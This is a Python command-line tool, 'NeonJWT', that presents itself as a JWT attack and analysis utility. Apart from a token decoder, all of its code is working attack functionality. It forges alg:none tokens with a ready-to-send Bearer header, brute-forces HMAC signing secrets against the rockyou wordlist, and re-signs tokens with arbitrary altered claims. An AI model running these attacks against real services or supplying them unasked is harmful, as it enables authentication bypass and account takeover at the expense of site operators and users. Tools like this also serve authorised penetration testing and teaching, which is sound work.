#!/usr/bin/env python3
"""NeonJWT - JWT Attack & Analysis Tool v1.0
Decode, forge, brute-force, alg:none attack, key confusion"""
import base64,json,hmac,hashlib,sys,time,argparse,re
C="\033[38;2;0;255;255m";G="\033[38;2;57;255;20m";R="\033[38;2;255;50;50m"
Y="\033[38;2;255;255;0m";B="\033[1m";E="\033[0m"
def b64d(s):
    s=s.replace("-","+").replace("_","/")
    return base64.b64decode(s+"=="*((4-len(s)%4)%4))
def b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def decode_jwt(token):
    parts=token.strip().split(".")
    if len(parts)!=3: return None,None,None
    try:
        header=json.loads(b64d(parts[0]))
        payload=json.loads(b64d(parts[1]))
        return header,payload,parts[2]
    except Exception as e: return None,None,None
def sign_hs256(header_b64,payload_b64,secret):
    msg=f"{header_b64}.{payload_b64}".encode()
    sig=hmac.new(secret.encode(),msg,hashlib.sha256).digest()
    return b64e(sig)
def make_token(header,payload,secret,alg="HS256"):
    h=dict(header); h["alg"]=alg
    hb=b64e(json.dumps(h,separators=(",",":")).encode())
    pb=b64e(json.dumps(payload,separators=(",",":")).encode())
    if alg.lower()=="none": return f"{hb}.{pb}."
    if alg=="HS256": return f"{hb}.{pb}.{sign_hs256(hb,pb,secret)}"
    return f"{hb}.{pb}."
print(f"{C}{B}\n      ██╗██╗    ██╗████████╗\n      ██║██║    ██║╚══██╔══╝\n      ██║██║ █╗ ██║   ██║\n  ██  ██║██║███╗██║   ██║\n  ╚█████╔╝╚███╔███╔╝   ██║\n   ╚════╝  ╚══╝╚══╝    ╚═╝\n  NeonJWT Attack Tool v1.0{E}")
def cmd_decode(token):
    header,payload,sig=decode_jwt(token)
    if not header: print(f"{R}Invalid JWT{E}"); return
    print(f"\n{Y}[HEADER]{E}"); [print(f"  {C}{k}{E}: {v}") for k,v in header.items()]
    print(f"\n{Y}[PAYLOAD]{E}")
    for k,v in payload.items():
        if k in("exp","iat","nbf"):
            try: ts=time.strftime("%Y-%m-%d %H:%M:%S",time.gmtime(v)); print(f"  {C}{k}{E}: {v} ({ts})")
            except: print(f"  {C}{k}{E}: {v}")
        else: print(f"  {C}{k}{E}: {v}")
    if "exp" in payload:
        expired=payload["exp"]<time.time()
        print(f"\n  {R if expired else G}Token is {'EXPIRED' if expired else 'VALID'}{E}")
    print(f"\n{Y}[SIGNATURE]{E}  {sig[:40]}...")
    print(f"\n{Y}[ALG]{E}  {header.get('alg','?')}")
    if header.get("alg","").upper()=="NONE":
        print(f"  {R}⚠ Algorithm is 'none' — no signature validation!{E}")
    elif header.get("alg","").upper() in("RS256","ES256"):
        print(f"  {Y}⚠ Asymmetric alg — consider key confusion attack{E}")
def cmd_none(token):
    header,payload,_=decode_jwt(token)
    if not header: print(f"{R}Invalid JWT{E}"); return
    forged=make_token(header,payload,"",alg="none")
    print(f"\n{R}[!] alg:none forged token:{E}\n  {G}{forged}{E}")
    print(f"\n{Y}Test with: Authorization: Bearer {forged}{E}")
def cmd_brute(token,wordlist):
    header,payload,sig=decode_jwt(token)
    if not header: print(f"{R}Invalid JWT{E}"); return
    parts=token.strip().split(".")
    msg=f"{parts[0]}.{parts[1]}".encode()
    sig_b=b64d(sig)
    print(f"{C}[*] Brute-forcing HMAC secret with {wordlist}...{E}")
    try:
        with open(wordlist) as f:
            for i,line in enumerate(f):
                secret=line.strip()
                h=hmac.new(secret.encode(),msg,hashlib.sha256).digest()
                if h==sig_b:
                    print(f"\n{G}[+] SECRET FOUND: '{secret}'{E}")
                    print(f"  Now you can forge any claims with this secret!")
                    return
                if i%10000==0 and i>0: print(f"\r  Tried {i} passwords...",end="",flush=True)
        print(f"\n{R}[-] Secret not found in wordlist{E}")
    except FileNotFoundError: print(f"{R}Wordlist not found: {wordlist}{E}")
def cmd_forge(token,secret,claims):
    header,payload,_=decode_jwt(token)
    if not header: print(f"{R}Invalid JWT{E}"); return
    new_payload=dict(payload)
    for c in claims:
        if "=" in c:
            k,v=c.split("=",1)
            try: v=json.loads(v)
            except: pass
            new_payload[k]=v
    forged=make_token(header,new_payload,secret)
    print(f"\n{G}[+] Forged token:{E}\n  {forged}")
    print(f"\n{Y}Modified claims:{E}")
    for k,v in new_payload.items():
        if k not in payload or payload[k]!=v:
            print(f"  {C}{k}{E}: {v}")
ap=argparse.ArgumentParser()
sub=ap.add_subparsers(dest="cmd")
dec=sub.add_parser("decode"); dec.add_argument("token")
none=sub.add_parser("none",help="alg:none attack"); none.add_argument("token")
brute=sub.add_parser("brute"); brute.add_argument("token"); brute.add_argument("--wordlist",default="/usr/share/wordlists/rockyou.txt")
forge=sub.add_parser("forge"); forge.add_argument("token"); forge.add_argument("--secret",default="secret"); forge.add_argument("claims",nargs="*",help="key=value")
args=ap.parse_args()
if args.cmd=="decode": cmd_decode(args.token)
elif args.cmd=="none": cmd_none(args.token)
elif args.cmd=="brute": cmd_brute(args.token,args.wordlist)
elif args.cmd=="forge": cmd_forge(args.token,args.secret,args.claims)
else: ap.print_help()
